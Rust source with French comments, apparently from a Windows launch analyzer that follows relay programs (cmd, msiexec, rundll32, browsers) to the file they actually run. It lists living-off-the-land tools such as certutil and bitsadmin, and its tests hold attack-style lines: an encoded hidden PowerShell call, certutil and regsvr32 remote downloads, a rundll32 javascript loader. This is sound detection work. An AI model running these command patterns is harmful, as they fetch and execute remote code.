//! Programmes « relais » : signés par leur éditeur, mais qui ne font que
//! lancer ou télécharger autre chose (`cmd /c …`, `msiexec /i …`,
//! `chrome https://…`).
//!
//! La signature du relais ne dit rien de ce qu'il lance. [`denouer`] suit la
//! ligne de commande jusqu'au fichier réellement lancé. Quand c'est
//! impossible, le lancement est marqué `opaque` : le verdict sera « Non
//! évalué », jamais « OK ».
//!
//! Fonctions pures : rien n'est lancé, seule l'existence des fichiers cités
//! est consultée.

use std::path::{Path, PathBuf};

use noyau::Environnement;

use crate::ligne_commande::{
    arguments, decouper, developper, est_absolu, nom_fichier, resoudre_programme, vers_chemin,
};
use crate::regles::{INTERPRETEURS, Lancement};

/// Relais emboîtés suivis au plus (`cmd /c cmd /c …`).
const PROFONDEUR: usize = 5;

/// Langages dont l'interpréteur est signé : le script passé en argument est
/// ce qui compte. Lancés seuls, ils sont jugés comme un programme ordinaire.
const LANGAGES: &[&str] = &[
    "python.exe",
    "pythonw.exe",
    "py.exe",
    "pyw.exe",
    "node.exe",
    "ruby.exe",
    "rubyw.exe",
    "perl.exe",
    "wperl.exe",
    "php.exe",
];

const NAVIGATEURS: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "brave.exe",
    "firefox.exe",
    "opera.exe",
    "vivaldi.exe",
    "iexplore.exe",
    "chromium.exe",
];

/// Outils de Windows capables de lancer ou d'installer autre chose, dont les
/// options ne sont pas interprétées : opaques dès qu'ils ont un argument.
const OPAQUES: &[&str] = &[
    "bash.exe",
    "bitsadmin.exe",
    "certutil.exe",
    "cmstp.exe",
    "curl.exe",
    "ftp.exe",
    "hh.exe",
    "ieexec.exe",
    "installutil.exe",
    "msbuild.exe",
    "msdt.exe",
    "odbcconf.exe",
    "regasm.exe",
    "regsvcs.exe",
    "ssh.exe",
    "tar.exe",
    "wmic.exe",
    "wsl.exe",
    "wt.exe",
];

/// Fichiers qu'un relais peut lancer lui-même.
const EXTENSIONS_LANCEES: &[&str] = &[
    "exe", "com", "bat", "cmd", "scr", "pif", "vbs", "vbe", "js", "jse", "wsf", "wsh", "ps1",
    "hta", "msi", "lnk", "cpl", "jar", "url",
];

/// Ce que fait un programme de sa ligne de commande.
#[derive(Debug, PartialEq, Eq)]
enum Suite {
    /// Pas un relais, ou relais utilisé pour lui-même : il est jugé tel quel.
    Soi,
    /// Lance une ou plusieurs autres commandes.
    Commandes(Vec<String>),
    /// Ouvre ou télécharge une adresse.
    Adresse,
    /// Navigateur lancé avec une extension prise dans un dossier.
    Extension,
    /// On ne sait pas ce qui est lancé.
    Opaque,
}

/// Option de ligne de commande (`-File`, `/s`, `//B`) plutôt que fichier.
/// Un `/` suivi d'un autre séparateur est un chemin (tests sous Linux).
fn est_option(a: &str) -> bool {
    a.starts_with('-')
        || (a.starts_with('/') && !a[1..].trim_start_matches('/').contains(['/', '\\']))
}

/// Le texte cite-t-il une adresse Internet ?
pub fn cite_adresse(texte: &str) -> bool {
    let bas = texte.to_ascii_lowercase();
    ["http://", "https://", "ftp://", "http:\\\\", "https:\\\\"]
        .iter()
        .any(|s| bas.contains(s))
}

fn est_lancable(texte: &str) -> bool {
    Path::new(texte.trim())
        .extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| EXTENSIONS_LANCEES.contains(&e.to_ascii_lowercase().as_str()))
}

fn entre_guillemets(texte: &str) -> String {
    format!("\"{}\"", texte.trim().trim_matches('"'))
}

/// Suite de la ligne après la première option qui vérifie `option`
/// (casse ignorée), sans toucher aux guillemets du reste.
fn apres_option(texte: &str, option: impl Fn(&str) -> bool) -> Option<&str> {
    let mut reste = texte.trim_start();
    while !reste.is_empty() {
        let mut guillemets = false;
        let fin = reste
            .char_indices()
            .find(|(_, c)| {
                if *c == '"' {
                    guillemets = !guillemets;
                }
                c.is_whitespace() && !guillemets
            })
            .map_or(reste.len(), |(i, _)| i);
        let suite = reste[fin..].trim_start();
        if option(&reste[..fin].to_ascii_lowercase()) {
            return Some(suite);
        }
        reste = suite;
    }
    None
}

/// Commandes d'une ligne `cmd`, séparées par `&`, `&&`, `|` et `||` hors
/// guillemets.
fn separer(texte: &str) -> Vec<String> {
    let mut commandes = vec![String::new()];
    let mut guillemets = false;
    let mut caracteres = texte.chars();
    while let Some(c) = caracteres.next() {
        match c {
            '"' => guillemets = !guillemets,
            // `^&` : caractère échappé, pas un séparateur.
            '^' if !guillemets => {
                if let (Some(suivant), Some(d)) = (caracteres.next(), commandes.last_mut()) {
                    d.push(suivant);
                }
                continue;
            }
            '&' | '|' if !guillemets => {
                commandes.push(String::new());
                continue;
            }
            _ => {}
        }
        if let Some(d) = commandes.last_mut() {
            d.push(c);
        }
    }
    commandes
        .into_iter()
        .map(|c| c.trim().trim_matches(['(', ')', '@']).trim().to_owned())
        .filter(|c| !c.is_empty())
        .collect()
}

/// `cmd` : options, puis `/c`, `/k` ou `/r` (parfois collés : `/s/c`).
fn cmd(args: &str) -> Suite {
    if args.trim().is_empty() {
        return Suite::Soi;
    }
    let bas = args.to_ascii_lowercase();
    // `/c` peut être collé à la commande (`/cstart …`) : premier trouvé.
    let Some(i) = ["/c", "/k", "/r"].iter().filter_map(|o| bas.find(o)).min() else {
        return Suite::Opaque;
    };
    if !bas[..i]
        .split_whitespace()
        .all(|o| o.starts_with('/') || o.is_empty())
    {
        return Suite::Opaque;
    }
    let corps = args[i + 2..].trim();
    // `cmd` retire les guillemets qui entourent toute la ligne, sauf s'ils
    // ne protègent qu'un chemin (`"C:\\a b.exe"`, `"C:\\a b.exe" "x"`).
    let corps = match corps.strip_prefix('"').and_then(|c| c.strip_suffix('"')) {
        Some(sans) => {
            let premier = sans.split('"').next().unwrap_or_default();
            if est_absolu(premier) && !premier.contains(['&', '|']) {
                corps
            } else {
                sans
            }
        }
        None => corps,
    };
    let commandes = separer(corps);
    if commandes.is_empty() {
        return Suite::Opaque;
    }
    Suite::Commandes(commandes.iter().map(|c| sans_start(c)).collect())
}

/// Retire `start "titre" /options` et `call` devant une commande.
fn sans_start(commande: &str) -> String {
    let (premier, reste) = commande
        .split_once(char::is_whitespace)
        .unwrap_or((commande, ""));
    match premier.to_ascii_lowercase().as_str() {
        "call" => reste.trim().to_owned(),
        "start" => {
            let mut r = reste.trim();
            if let Some(titre) = r.strip_prefix('"')
                && let Some(fin) = titre.find('"')
                && !titre[fin + 1..].trim().is_empty()
            {
                r = titre[fin + 1..].trim();
            }
            while r.starts_with('/') && r.split_whitespace().next().is_some_and(est_option) {
                let (option, suite) = r.split_once(char::is_whitespace).unwrap_or((r, ""));
                r = suite.trim();
                // `/d dossier` prend une valeur.
                if option.eq_ignore_ascii_case("/d") {
                    r = r
                        .split_once(char::is_whitespace)
                        .map_or("", |(_, s)| s.trim());
                }
            }
            r.to_owned()
        }
        _ => commande.to_owned(),
    }
}

/// `conhost --headless commande` ; sans commande, `conhost` lui-même.
fn conhost(args: &str) -> Suite {
    let mut r = args.trim();
    while let Some((mot, suite)) = r
        .split_once(char::is_whitespace)
        .or((!r.is_empty()).then_some((r, "")))
    {
        let valeur = mot.starts_with("0x") || mot.bytes().all(|c| c.is_ascii_digit());
        if !(mot == "--" || mot.starts_with('-') || valeur) {
            return Suite::Commandes(vec![r.to_owned()]);
        }
        r = suite.trim();
    }
    Suite::Soi
}

fn msiexec(args: &[String]) -> Suite {
    for (i, a) in args.iter().enumerate() {
        let bas = a.to_ascii_lowercase();
        let Some(option) = bas.strip_prefix(['/', '-']) else {
            continue;
        };
        // Service Windows Installer et inscription : rien d'autre n'est lancé.
        if matches!(option, "v" | "regserver" | "unregserver" | "y" | "z") {
            return Suite::Soi;
        }
        let colle = ["package", "i", "a", "x", "f", "j", "update", "p"]
            .iter()
            .find(|o| option.starts_with(**o));
        if let Some(o) = colle {
            let valeur = if option.len() > o.len() {
                Some(&a[1 + o.len()..])
            } else {
                args.get(i + 1).map(String::as_str)
            };
            if let Some(v) = valeur.filter(|v| est_absolu(v) && !v.contains('{')) {
                return Suite::Commandes(vec![entre_guillemets(v)]);
            }
        }
    }
    if args.is_empty() {
        Suite::Soi
    } else {
        Suite::Opaque
    }
}

/// `explorer programme` lance le programme ; un dossier ou une option
/// (`/factory,…`) n'ouvre qu'une fenêtre.
fn explorer(args: &[String]) -> Suite {
    match args.iter().find(|a| !est_option(a)) {
        None => Suite::Soi,
        Some(a) if est_lancable(a) => Suite::Commandes(vec![entre_guillemets(a)]),
        Some(a) if est_absolu(a) => Suite::Soi,
        Some(_) => Suite::Opaque,
    }
}

/// `rundll32 dll,fonction …` : la DLL est jugée à part ; ici, ce que la
/// fonction appelée lance à son tour.
fn dll(args: &[String]) -> Suite {
    let mut fichiers = args.iter().filter(|a| !est_option(a));
    match fichiers.next() {
        None => Suite::Soi,
        Some(a) if a.to_ascii_lowercase().starts_with("javascript:") => Suite::Opaque,
        Some(_) => match fichiers.find(|a| est_lancable(a)) {
            Some(a) => Suite::Commandes(vec![entre_guillemets(a)]),
            None => Suite::Soi,
        },
    }
}

fn suite(nom: &str, texte: &str) -> Suite {
    let args = arguments(texte);
    let options: Vec<String> = args.iter().map(|a| a.to_ascii_lowercase()).collect();
    let relais = matches!(
        nom,
        "cmd.exe"
            | "conhost.exe"
            | "msiexec.exe"
            | "explorer.exe"
            | "rundll32.exe"
            | "regsvr32.exe"
            | "forfiles.exe"
            | "pcalua.exe"
            | "java.exe"
            | "javaw.exe"
    );
    if NAVIGATEURS.contains(&nom) {
        return if options.iter().any(|o| o.starts_with("--load-extension")) {
            Suite::Extension
        } else if cite_adresse(texte) {
            Suite::Adresse
        } else {
            Suite::Soi
        };
    }
    let resultat = match nom {
        "cmd.exe" => cmd(texte),
        "conhost.exe" => conhost(texte),
        "msiexec.exe" => msiexec(&args),
        "explorer.exe" => explorer(&args),
        "rundll32.exe" | "regsvr32.exe" => dll(&args),
        "forfiles.exe" => match apres_option(texte, |o| o == "/c") {
            Some(c) => Suite::Commandes(vec![c.trim().trim_matches('"').to_owned()]),
            None => Suite::Opaque,
        },
        "pcalua.exe" => match apres_option(texte, |o| o == "-a") {
            Some(c) => Suite::Commandes(vec![c.to_owned()]),
            None if args.is_empty() => Suite::Soi,
            None => Suite::Opaque,
        },
        "java.exe" | "javaw.exe" => {
            match apres_option(texte, |o| o == "-jar").and_then(|c| arguments(c).first().cloned()) {
                Some(jar) => Suite::Commandes(vec![entre_guillemets(&jar)]),
                None if args.is_empty() => Suite::Soi,
                None => Suite::Opaque,
            }
        }
        n if OPAQUES.contains(&n) && !args.is_empty() => Suite::Opaque,
        _ => return Suite::Soi,
    };
    // `cmd` et ses semblables : l'adresse est cherchée dans la commande
    // suivie, qui peut être un programme ordinaire.
    let suivie = matches!(
        resultat,
        Suite::Commandes(_) if matches!(nom, "cmd.exe" | "conhost.exe" | "forfiles.exe" | "pcalua.exe")
    );
    if !suivie && (relais || OPAQUES.contains(&nom)) && cite_adresse(texte) {
        return Suite::Adresse;
    }
    resultat
}

/// Script passé à un interpréteur.
fn script<'a>(nom: &str, args: &'a [String]) -> Option<&'a String> {
    match nom {
        "powershell.exe" | "pwsh.exe" => args
            .iter()
            .position(|a| matches!(a.to_ascii_lowercase().as_str(), "-file" | "-f" | "/file"))
            .and_then(|i| args.get(i + 1)),
        _ => args.iter().find(|a| !est_option(a)),
    }
}

/// Chemin d'un argument désignant un fichier (script, DLL).
fn chemin_argument(
    texte: &str,
    env: &Environnement,
    existe: &dyn Fn(&Path) -> bool,
) -> Option<PathBuf> {
    let texte = texte.trim();
    if est_absolu(texte) {
        Some(vers_chemin(texte))
    } else {
        resoudre_programme(texte, env, existe)
    }
}

/// Lancements réels d'une ligne de commande brute (avec `%VAR%`) : un seul
/// en général, plusieurs pour `cmd /c a & b`. Jamais vide. `programme` reste
/// le premier programme de la ligne ; les signatures sont à remplir par
/// l'appelant.
pub fn denouer(ligne: &str, env: &Environnement, existe: &dyn Fn(&Path) -> bool) -> Vec<Lancement> {
    let mut sortie = Vec::new();
    suivre(ligne, env, existe, None, None, 0, &mut sortie);
    sortie
}

fn suivre(
    ligne: &str,
    env: &Environnement,
    existe: &dyn Fn(&Path) -> bool,
    premier: Option<&Path>,
    relais: Option<&str>,
    profondeur: usize,
    sortie: &mut Vec<Lancement>,
) {
    let developpee = developper(ligne, env);
    let commande = decouper(&developpee, existe);
    let resolu = resoudre_programme(&commande.programme, env, existe);
    let mut nom = resolu
        .as_deref()
        .and_then(nom_fichier)
        .or_else(|| nom_fichier(Path::new(&commande.programme.replace('\\', "/"))))
        .unwrap_or_default();
    if !nom.is_empty() && !nom.contains('.') {
        nom.push_str(".exe");
    }
    let mut l = Lancement {
        programme: premier.map(Path::to_path_buf).or_else(|| resolu.clone()),
        cible: resolu.clone(),
        relais: relais.map(str::to_owned),
        ..Lancement::default()
    };
    // Relais qui ouvre directement une adresse (`cmd /c start https://…`).
    if relais.is_some() && cite_adresse(&commande.programme) {
        l.adresse = true;
        l.cible = None;
        sortie.push(l);
        return;
    }
    let args = arguments(&commande.arguments);
    if INTERPRETEURS.contains(&nom.as_str()) {
        l.cible = script(&nom, &args).and_then(|s| chemin_argument(s, env, existe));
        l.interpreteur = Some(nom);
        sortie.push(l);
        return;
    }
    if LANGAGES.contains(&nom.as_str())
        && let Some(s) = script(&nom, &args)
    {
        l.cible = chemin_argument(s, env, existe);
        l.interpreteur = Some(nom);
        sortie.push(l);
        return;
    }
    if matches!(nom.as_str(), "rundll32.exe" | "regsvr32.exe")
        && let Some(texte) = args.iter().find(|a| !est_option(a))
    {
        let fichier = texte.split(',').next().unwrap_or(texte);
        match chemin_argument(fichier, env, existe) {
            Some(dll) => l.cible = Some(dll),
            // Un nom seul introuvable ne charge rien ; un chemin relatif
            // dépend du dossier courant, inconnu ici.
            None => l.opaque = fichier.contains(['\\', '/', ':']),
        }
    }
    match suite(&nom, &commande.arguments) {
        Suite::Soi => sortie.push(l),
        Suite::Adresse => {
            l.adresse = true;
            sortie.push(l);
        }
        Suite::Extension => {
            l.extension = true;
            sortie.push(l);
        }
        Suite::Commandes(c) if profondeur < PROFONDEUR => {
            // Une DLL suspecte reste jugée, en plus de ce qu'elle lance.
            if l.cible != resolu {
                sortie.push(l.clone());
            }
            let premier = l.programme.as_deref();
            let relais = relais.unwrap_or(&nom);
            for ligne in &c {
                suivre(
                    ligne,
                    env,
                    existe,
                    premier,
                    Some(relais),
                    profondeur + 1,
                    sortie,
                );
            }
        }
        Suite::Commandes(_) | Suite::Opaque => {
            l.opaque = true;
            sortie.push(l);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use noyau::RegistreMemoire;
    use std::sync::Arc;

    fn env() -> Environnement {
        Environnement::sous_racine(Path::new("/r"), Arc::new(RegistreMemoire::new()))
    }

    /// Tout programme cité par son seul nom existe dans `System32`, sauf
    /// `del`, `echo`…
    fn denoue(ligne: &str) -> Vec<Lancement> {
        denouer(ligne, &env(), &|p| {
            let nom = nom_fichier(p).unwrap_or_default();
            p.starts_with("/r/Windows/System32")
                && nom.contains('.')
                && !["del.exe", "echo.exe", "rmdir.exe", "absente.dll"].contains(&nom.as_str())
        })
    }

    fn cible(l: &Lancement) -> String {
        l.cible
            .as_deref()
            .map(|c| c.to_string_lossy().replace('\\', "/"))
            .unwrap_or_default()
    }

    #[test]
    fn suit_la_commande_jusqu_au_fichier() {
        for (ligne, attendu) in [
            (r"cmd.exe /c %APPDATA%\x\maj.bat", "/r/AppData/x/maj.bat"),
            (r#"cmd /c "%APPDATA%\x\maj.bat""#, "/r/AppData/x/maj.bat"),
            (r#"cmd /s /c ""/o/a b.exe" -x""#, "/o/a b.exe"),
            (r#"cmd /c start "" /min "/o/a.exe""#, "/o/a.exe"),
            (r"cmd /c start /d /tmp /b /o/a.exe -x", "/o/a.exe"),
            ("cmd /q/c call /o/a.bat > nul", "/o/a.bat"),
            ("cmd /c cmd /c /o/a.exe", "/o/a.exe"),
            ("conhost --headless /o/a.exe", "/o/a.exe"),
            ("msiexec /q /i /o/a.msi", "/o/a.msi"),
            ("msiexec /i/o/a.msi /qn", "/o/a.msi"),
            ("explorer /o/a.exe", "/o/a.exe"),
            ("forfiles /p /x /m a /c /o/a.exe", "/o/a.exe"),
            ("pcalua -a /o/a.exe", "/o/a.exe"),
            ("javaw -Xmx1g -jar /o/a.jar", "/o/a.jar"),
            ("pythonw /o/a.py", "/o/a.py"),
        ] {
            let l = denoue(ligne);
            assert_eq!(l.len(), 1, "{ligne} : {l:?}");
            assert_eq!(cible(&l[0]), attendu, "{ligne}");
            assert!(!l[0].opaque && !l[0].adresse, "{ligne}");
        }
    }

    #[test]
    fn plusieurs_commandes() {
        let l = denoue(r#"cmd /c "/o/a.exe & /o/b.exe && /o/c d^&e""#);
        let cibles: Vec<String> = l.iter().map(cible).collect();
        assert_eq!(cibles, ["/o/a.exe", "/o/b.exe", "/o/c"]);
        assert!(l.iter().all(|l| l.relais.as_deref() == Some("cmd.exe")));
    }

    #[test]
    fn interpreteur_derriere_un_relais() {
        for ligne in [
            "cmd /c powershell -w hidden -enc SQBFAFgA",
            "conhost.exe --headless powershell -enc SQBFAFgA",
        ] {
            let l = denoue(ligne);
            assert_eq!(l[0].interpreteur.as_deref(), Some("powershell.exe"));
        }
    }

    #[test]
    fn adresses_et_extensions() {
        for ligne in [
            "cmd /c start https://exemple.test",
            "msiexec /q /i https://exemple.test/a.msi",
            "explorer https://exemple.test",
            "curl -o a.exe https://exemple.test/a.exe",
            "cmd /c curl -o a.exe https://exemple.test/a.exe",
            "certutil -urlcache -f https://exemple.test/a.exe a.exe",
            "regsvr32 /s /n /u /i:https://exemple.test/a.sct scrobj.dll",
            "rundll32 url.dll,FileProtocolHandler https://exemple.test",
            "chrome https://exemple.test",
        ] {
            assert!(denoue(ligne)[0].adresse, "{ligne}");
        }
        assert!(denoue(r"chrome --load-extension=/x")[0].extension);
        // Un programme ordinaire peut recevoir une adresse (serveur, mise à
        // jour) : sa signature suffit.
        assert!(!denoue("/o/agent.exe --serveur=https://exemple.test")[0].adresse);
    }

    #[test]
    fn opaque_plutot_que_rassurant() {
        for ligne in [
            "cmd /q",
            r#"rundll32 javascript:"\..\mshtml,RunHTMLApplication""#,
            r"rundll32 x\y.dll,Main",
            "msiexec /x {0000-11}",
            "wmic process call create a.exe",
            "bitsadmin /transfer a",
        ] {
            let l = denoue(ligne);
            assert!(l[0].opaque, "{ligne} : {l:?}");
        }
        // Commande interne de `cmd` : aucun fichier à juger.
        assert_eq!(denoue("cmd /c del /q x")[0].cible, None);
    }

    #[test]
    fn usages_normaux_de_windows() {
        for ligne in [
            "msiexec.exe /V",
            "explorer.exe",
            "explorer.exe /NOUACCHECK",
            "rundll32.exe shell32.dll,Control_RunDLL",
            "rundll32.exe /d acproxy.dll,PerformAutochkOperations",
            "rundll32.exe absente.dll,Tache",
            "conhost.exe 0xffffffff -ForceV1",
            "chrome.exe --no-startup-window /prefetch:5",
            "sc.exe start w32time task_started",
        ] {
            let l = denoue(ligne);
            assert_eq!(l.len(), 1);
            assert!(
                !l[0].opaque && !l[0].adresse && l[0].relais.is_none() && l[0].cible.is_some(),
                "{ligne} : {l:?}"
            );
        }
    }

    #[test]
    fn boucle_bornee() {
        let ligne = format!("{} /o/a.exe", "cmd /c ".repeat(50));
        let l = denoue(&ligne);
        assert_eq!(l.len(), 1);
        assert!(l[0].opaque);
    }

    proptest::proptest! {
        #[test]
        fn jamais_de_panique(s in "\\PC{0,80}", r in "(cmd|conhost|msiexec|explorer|rundll32|forfiles|java|chrome) ") {
            for ligne in [format!("{r}{s}"), format!("cmd /c {s}"), s] {
                let l = denoue(&ligne);
                proptest::prop_assert!(!l.is_empty());
            }
        }
    }
}
